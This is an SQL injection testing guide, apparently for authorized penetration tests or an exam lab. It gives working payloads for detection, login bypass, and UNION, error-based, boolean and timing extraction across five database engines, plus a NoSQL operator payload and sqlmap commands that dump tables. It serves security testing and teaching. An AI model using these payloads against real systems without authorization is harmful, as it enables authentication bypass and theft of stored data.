# 🎯 SQL Injection — Live Operator Guide

> **Objective:** identify an injectable input, choose an observable channel, and retrieve only the value needed. Work only within the authorized scope.

## The operating loop

```text
  1  Capture a valid request and its normal response
  2  Test one input and verify a reproducible difference
  3  Choose the channel that actually works
  4  Identify the database and retrieve the answer
  5  Preserve proof; repeat for other in-scope inputs
```

**At any point:** if the answer is already visible, stop extracting. If asked for a count, test all relevant inputs and count confirmed findings, not payloads or error pages.

### Input conventions

- Examples use `1` as the original value. Substitute the real value and change **one** input at a time.
- SQL syntax depends on where the value lands. The single-quoted and numeric tests below are starting points, not universal payloads. Parentheses, double quotes, `LIKE` patterns and JSON structure may require adjustment.
- Suffix examples use `-- -` to comment out the remaining SQL; the space after `--` matters for MySQL. Remove the initial `'` in a numeric context. Encode the **parameter value** as its transport requires; avoid double encoding.
- `<PARAM>`, `<TABLE>`, `<SCHEMA>`, `<COLUMN>`, `<KEY>` and `<OFFSET>` are placeholders. Quote placeholder values in shell commands.

---

## 1 · Establish a trustworthy baseline

1. In Burp, find a valid request for the relevant feature. Include query/body parameters, hidden fields, cookies and headers when selecting candidates.
2. Send it to Repeater. Record the normal status, redirects, response body and any stable indicator, such as a product name or “no results”.
3. Keep a clean copy of the raw request, including authentication, in `recon/request.txt`. Refresh the request if its session or CSRF token expires.

```bash
mkdir -p recon
mousepad recon/request.txt &
```

For a login, first record the behavior for an invalid username/password. When testing a state-changing request, consider side effects before sending it again.

## 2 · Find an observable difference

In Repeater, send each value separately and compare against the baseline:

```text
1'
1' AND '1'='1
1' AND '1'='2
1 AND 1=1
1 AND 1=2
```

Repeat a promising true/false pair and swap or change the conditions. A SQL error can reveal query context; a **repeatable SQL-specific effect**, not merely an error, supports a finding. If both pairs look identical, try an appropriate alternative context or input; absence of a difference is not proof of safety.

### Login branch

If a login form is in scope, try these in the username, then password if appropriate, with the other field arbitrary:

```text
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
```

Verify a protected page is accessible as an authenticated user. A redirect or a changed error alone is not a bypass; application-side authentication checks can prevent bypass even where SQL injection exists.

## 3 · Follow the response, not an assumed technique

| Observation | Interpretation | Action |
|---|---|---|
| Quote causes a database error | Lead; may reveal the engine | Repeat controls and identify the engine |
| True/false differ consistently | Boolean channel candidate | Use **Boolean** or **sqlmap** |
| A UNION marker appears in the response | Visible data channel | Use **UNION** |
| A chosen value appears inside an error | Error data channel | Use **Error** |
| Only a conditional true request reliably delays | Possible timing channel | Use **Timing**, last resort |
| `403`, generic error or no change | Filter, wrong context or no observable channel | Check transport/session and try another input; do not claim a finding |

Database error messages, application configuration and sqlmap can identify the engine. A single compatible function is only a clue: functions overlap, permissions vary and errors may be hidden. A reliable blind channel can be passed to sqlmap before a manual fingerprint.

---

## 4 · Extract through the working channel

### A. UNION: the application displays a row

**Find the shape.** Increase the index until the response changes; the previous number is a candidate count. Confirm by finding a visible marker in a matching UNION result:

```text
' ORDER BY 1-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,'marker',NULL-- -
' UNION ALL SELECT NULL,'marker',NULL FROM dual-- -    Oracle
```

Try the marker in each position. The example uses three columns; adapt the count. If the page displays only original rows, try an invalid original value or a false original condition. A normal response without the marker does not establish a working UNION.

**Read data.** Put a query from the engine table below after `' UNION ALL ` and before `-- -`. Each example assumes **three columns, second visible**; adapt both. Qualify table names and cast values to a compatible text type when needed.

| Database | Version query | Current database query |
|---|---|---|
| MySQL / MariaDB | `SELECT NULL,@@version,NULL` | `SELECT NULL,DATABASE(),NULL` |
| SQL Server | `SELECT NULL,@@version,NULL` | `SELECT NULL,DB_NAME(),NULL` |
| PostgreSQL | `SELECT NULL,version(),NULL` | `SELECT NULL,current_database(),NULL` |
| Oracle | `SELECT NULL,banner,NULL FROM v$version` | `SELECT NULL,SYS_CONTEXT('USERENV','DB_NAME'),NULL FROM dual` |
| SQLite | `SELECT NULL,sqlite_version(),NULL` | File-based; no equivalent server DB name |

**Find only the table and column needed:**

| Database | Table query | Column query |
|---|---|---|
| MySQL / MariaDB | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=DATABASE()` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='<TABLE>'` |
| SQL Server / PostgreSQL | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Oracle | `SELECT NULL,table_name,NULL FROM all_tables WHERE owner='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM all_tab_columns WHERE owner='<SCHEMA>' AND table_name='<TABLE>'` |
| SQLite | `SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'` | `SELECT NULL,name,NULL FROM pragma_table_info('<TABLE>')` |

Oracle names are often uppercase; `v$version` requires access. SQLite's table-valued pragma requires SQLite 3.16+. For a question about a column's position, use `ordinal_position` in `information_schema`, `column_id` in Oracle, or `cid` in SQLite; order and verify the result.

**Read one row:** `' UNION ALL SELECT NULL,<COLUMN>,NULL FROM <TABLE>-- -`. If only one row displays, put the appropriate scalar expression below in the visible column. `<KEY>` must order rows stably; `<OFFSET>` starts at zero.

| Database | Scalar expression |
|---|---|
| MySQL / MariaDB, PostgreSQL, SQLite | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |
| SQL Server, Oracle 12c+ | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

Example: `' UNION ALL SELECT NULL,<EXPRESSION>,NULL-- -`; add `FROM dual` before the comment for Oracle. Pagination support depends on version.

### B. Error: the response exposes query results

```text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -   MySQL / MariaDB
' AND 1=CONVERT(int,(SELECT @@version))-- -                  SQL Server
' AND 1=CAST((SELECT version()) AS int)-- -                  PostgreSQL
```

The value itself must appear in the error; a generic `500` is not a data channel. Replace the subquery with a single-row, single-column query. MySQL's XML function can be unavailable; conversion examples need text that cannot be converted to an integer. There is no portable value-bearing example here for Oracle or SQLite: use another channel. If output is truncated, extract chunks with `SUBSTRING` on MySQL/SQL Server/PostgreSQL or `SUBSTR` on Oracle/SQLite.

### C. Boolean: only true and false look different

Once controls are repeatable, use sqlmap below. For a small manual fallback, insert a predicate into:

```text
' AND (<PREDICATE>)-- -
```

| Database | Example: compare the first character |
|---|---|
| MySQL / MariaDB | `ASCII(SUBSTRING((SELECT DATABASE()),1,1))>77` |
| SQL Server | `ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>77` |
| PostgreSQL | `ASCII(SUBSTRING((SELECT current_database()),1,1))>77` |
| Oracle | `ASCII(SUBSTR((SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual),1,1))>77` |
| SQLite | `unicode(substr((SELECT sqlite_version()),1,1))>77` |

Compare each result to known controls; vary the character position and threshold. These examples assume ASCII-compatible characters. For a table value, make the subquery return exactly one row.

### D. Timing: no other observable channel

First measure several baseline requests. Compare repeated true (`1=1`) and false (`1=2`) controls; one slow response is not proof. Stop if the target becomes unstable.

```text
' AND IF(1=1,SLEEP(3),0)=0-- -                                                  MySQL / MariaDB
'; IF (1=1) WAITFOR DELAY '0:0:3'-- -                                            SQL Server: stacked queries
' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)=1-- -  PostgreSQL
' AND (CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',3) ELSE 1 END)=1-- -   Oracle: package access required
```

SQLite has no built-in sleep; do not create delays using expensive joins. If timing is the only oracle, the sqlmap configuration below excludes it. As a bounded last resort, substitute an engine-matched predicate from **C** for `1=1` and infer only the small answer needed; otherwise record the limitation. Avoid automated time-based or bulk timing extraction on a shared exam target.

---

## sqlmap · Hand off repetitive work

Use the clean saved request, not the injected Repeater request. In a Kali Bash terminal:

```bash
SQLMAP=(sqlmap -r "recon/request.txt" -p "<PARAM>" --batch --technique=BEU --risk=1 --threads=2)
"${SQLMAP[@]}" --level=1
"${SQLMAP[@]}" --banner --current-db
"${SQLMAP[@]}" --dbs
"${SQLMAP[@]}" -D "<DB>" --tables
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" --columns
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" -C "<COLUMN>" --dump --where="<condition>"
```

Run only the commands required. Omit `--where` if no specific row condition is known. DBMS support differs, particularly for SQLite. To use Burp as a proxy, add `--proxy="http://127.0.0.1:8080"` to the array and ensure the listener is running.

Run one instance at a time. `BEU` limits tests to boolean, error and UNION; it excludes time-based, stacked and inline-query techniques, so it can miss findings that require them. `--risk=1` is not a guarantee of harmlessness: consider side effects, avoid write operations and stop if unstable. If detection fails, check the request and retry once with `--level=3 --risk=1`; a tool miss does not invalidate reproducible manual evidence.

---

## 5 · Finish and move on

Record the endpoint, input, baseline/control, working payload, observable result, engine if known, technique and exact answer. Save the clean request and evidence outside the disposable environment. If another input or authenticated feature appears, repeat the operating loop.

**Conditional branches**

- **NoSQL:** if a MongoDB error or operator-bearing input points to it, test separately in Burp; for example, replace a JSON field's scalar with `{"$ne":null}` and verify actual access. JSON alone is not a NoSQL indicator; sqlmap targets SQL databases.
- **Out-of-band:** only if the scope permits callbacks and other channels fail; check that a listener is reachable before testing. Lack of a callback is inconclusive.

## Recovery table

| Blocker | Next move |
|---|---|
| No response difference | Recheck string/numeric context, parentheses, encoding, session and other inputs; identical output is inconclusive. |
| Differences are inconsistent | Repeat and reverse controls; isolate CSRF, caching, redirects, dynamic data and network variation. |
| Login redirects but access fails | Request a protected page and verify the authenticated identity. |
| UNION count or marker fails | Recheck count and every position; confirm text compatibility, original-row suppression and Oracle `FROM dual`. |
| Wrong or missing schema/data | Check DBMS, schema/owner, case, permissions, single-row queries and pagination/version support. |
| Error is generic or truncated | Do not treat it as data; extract smaller chunks or switch channels. |
| sqlmap finds nothing or target slows | Verify parameter, session, CSRF and proxy; try level 3 once; stop if unstable. |
| Timing varies | Repeat baselines and true/false controls; check permissions, engine syntax and network variance. |
| `403` or a reset | Check encoding and filtering; restore saved requests and refresh expired session tokens. |
